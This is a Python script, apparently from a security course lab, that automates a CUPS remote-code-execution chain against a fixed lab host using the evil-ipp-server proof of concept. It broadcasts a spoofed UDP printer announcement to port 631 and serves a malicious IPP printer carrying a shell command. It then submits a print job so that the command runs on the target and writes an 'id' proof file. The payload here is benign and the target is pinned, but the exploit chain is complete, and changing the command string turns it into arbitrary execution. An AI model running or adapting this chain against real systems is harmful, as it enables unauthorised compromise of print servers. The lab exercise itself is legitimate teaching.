#!/usr/bin/env python3
"""Run the bounded CPEG CUPS proof and save a student-owned evidence transcript.

This helper is intentionally fixed to Target Host A. It sends one discovery
datagram, creates a token-named queue, submits one small print job, and reads
only that token's proof file from the read-only proof viewer. It does not
create a shell, modify an existing queue, or access host-management services.
"""
import argparse
import importlib.util
import ipaddress
import json
from pathlib import Path
import re
import secrets
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request

TARGET = "10.8.1.14"
PROOF = "10.8.1.19"
CALLBACK_PORT = 8000
UPSTREAM_COMMIT = "685b5206148b182301a90b7d2363a97a2690ef71"
TOKEN_RE = re.compile(r"[A-Za-z0-9][A-Za-z0-9_-]{11,39}$")


def fail(message):
    raise SystemExit("ERROR: " + message)


def run(args, *, check=True):
    result = subprocess.run(args, text=True, capture_output=True)
    if check and result.returncode:
        fail("command failed: " + " ".join(args) + "\n" + result.stderr.strip())
    return result


def own_vpn_ip(value):
    address = ipaddress.ip_address(value)
    if address not in ipaddress.ip_network("10.8.0.0/24"):
        fail("--vpn-ip must be your assigned 10.8.0.x VPN address")
    last = int(str(address).rsplit(".", 1)[1])
    if not (20 <= last <= 25 or 50 <= last <= 89):
        fail("--vpn-ip must be an assigned instructor or student lab address")
    return str(address)


def verify_route():
    record = json.loads(run(["ip", "-json", "route", "get", TARGET]).stdout)[0]
    device = str(record.get("dev", ""))
    if not device.startswith(("tun", "tap", "ovpn")):
        fail("Target route is not a VPN tunnel. Reconnect OpenVPN inside Kali first.")
    return device


def load_upstream(path):
    poc = path / "poc.py"
    if not poc.is_file():
        fail("--upstream must be the pinned evil-ipp-server checkout containing poc.py")
    sys.path.insert(0, str(path.resolve()))
    spec = importlib.util.spec_from_file_location("cpeg_ipp", poc)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    from ippserver.constants import SectionEnum, TagEnum
    return module, SectionEnum, TagEnum


def find_queue(token, deadline):
    """Return the queue associated with this IPP URI, not another student's queue."""
    uri_suffix = "/printers/cpeg-" + token
    while time.monotonic() < deadline:
        result = run(["lpstat", "-h", TARGET, "-v"], check=False)
        if result.returncode == 0:
            for line in result.stdout.splitlines():
                # Typical output: device for cpeg-<token>: ipp://.../printers/cpeg-<token>
                match = re.match(r"device for ([^:]+):\s+\S*" + re.escape(uri_suffix) + r"\s*$", line)
                if match:
                    return match.group(1), line
        time.sleep(2)
    fail("Timed out waiting for your token-named CUPS queue. Save the listener log and stop.")


def fetch_proof(token, deadline):
    request = urllib.request.Request("http://%s:8080/%s.txt" % (PROOF, token), headers={"User-Agent": "CPEG-CUPS-selfcheck/1"})
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    while time.monotonic() < deadline:
        try:
            with opener.open(request, timeout=3) as response:
                body = response.read(4096).decode("utf-8", "replace")
            if "CPEG_" + token in body and "uid=" in body:
                return body
        except OSError:
            pass
        time.sleep(2)
    fail("No proof file appeared. Preserve the transcript; do not retry repeatedly.")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--upstream", required=True, type=Path, help="Pinned evil-ipp-server checkout")
    parser.add_argument("--vpn-ip", required=True, help="Your assigned 10.8.0.x VPN address")
    parser.add_argument("--token", help="Optional 12-40 character token; generated when omitted")
    parser.add_argument("--output", type=Path, help="Evidence JSON path (default: cups-proof-<token>.json)")
    args = parser.parse_args()
    token = args.token or ("cpeg_" + secrets.token_urlsafe(12).replace("-", "A").replace("_", "B"))
    if not TOKEN_RE.fullmatch(token):
        fail("token must contain 12-40 letters, digits, underscores, or hyphens")
    for tool in ("ip", "lp", "lpstat"):
        if not shutil.which(tool):
            fail("missing %s. Install the Kali cups-client package before starting." % tool)
    vpn_ip = own_vpn_ip(args.vpn_ip)
    route_device = verify_route()
    module, SectionEnum, TagEnum = load_upstream(args.upstream)
    output = args.output or Path("cups-proof-" + token + ".json")
    if output.exists():
        fail("refusing to overwrite " + str(output))
    transcript = {"token": token, "vpn_ip": vpn_ip, "target": TARGET, "proof_viewer": PROOF,
                  "route_device": route_device, "upstream_commit": UPSTREAM_COMMIT,
                  "started_at_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    uri = "http://%s:%d/printers/cpeg-%s" % (vpn_ip, CALLBACK_PORT, token)
    proof_path = "/cpeg-proofs/%s.txt" % token
    # This is the full authorized target-side effect: a token and the CUPS process id.
    command = "printf CPEG_%s > %s; id >> %s" % (token, proof_path, proof_path)

    class ClassroomPrinter(module.MaliciousPrinter):
        def printer_list_attributes(self):
            attrs = super().printer_list_attributes()
            attrs[(SectionEnum.printer, b"printer-uri-supported", TagEnum.uri)] = [uri.encode()]
            attrs[(SectionEnum.printer, b"printer-name", TagEnum.name_without_language)] = [("cpeg-" + token).encode()]
            attrs[(SectionEnum.printer, b"printer-info", TagEnum.text_without_language)] = [("CPEG " + token).encode()]
            return attrs

    server = module.IPPServer((vpn_ip, CALLBACK_PORT), module.IPPRequestHandler, ClassroomPrinter(command))
    worker = threading.Thread(target=server.serve_forever, daemon=True)
    worker.start()
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as udp:
            message = ('0 3 %s "CPEG lab" "cpeg-%s"' % (uri, token)).encode()
            udp.sendto(message, (TARGET, 631))
        transcript["announcement"] = {"destination": TARGET + ":631/udp", "uri": uri}
        queue, queue_line = find_queue(token, time.monotonic() + 45)
        transcript["queue"] = {"name": queue, "lpstat": queue_line}
        with tempfile.NamedTemporaryFile("w", prefix="cpeg-cups-", suffix=".txt", delete=False) as job:
            job.write("CPEG bounded print job " + token + "\n")
            job_path = job.name
        try:
            submitted = run(["lp", "-h", TARGET, "-d", queue, job_path]).stdout.strip()
        finally:
            Path(job_path).unlink(missing_ok=True)
        transcript["print_job"] = submitted
        transcript["proof"] = fetch_proof(token, time.monotonic() + 45).strip()
        transcript["completed_at_utc"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        output.write_text(json.dumps(transcript, indent=2) + "\n")
        print("SUCCESS: self-verifying CUPS proof saved to", output)
        print("Queue:", queue)
        print("Proof:", transcript["proof"])
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
